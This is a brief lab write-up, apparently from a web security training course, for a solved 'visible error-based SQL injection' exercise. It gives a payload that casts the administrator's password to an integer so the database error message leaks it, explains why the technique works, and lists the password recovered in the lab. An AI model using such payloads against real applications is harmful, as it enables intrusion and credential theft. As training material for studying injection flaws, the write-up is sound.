# Lab 13 — SQL Injection: Visible error-based SQL injection

**Level:** Practitioner | **Status:** Solved

## Payload

```
' AND CAST((SELECT password FROM users WHERE username='administrator') AS int)--
```

## Why it worked

Casting a string to an incompatible type makes the database's own verbose error message embed the actual value it failed to cast — the data leaks straight into the error text, no bit-by-bit extraction needed.

## Extra context

**Password recovered:** `8h95erh6tj7ruwOlbq9v`.

---

[← Lab 12](./lab-12.md) · [All SQL injection labs](./README.md) · [Lab 14 →](./lab-14.md)
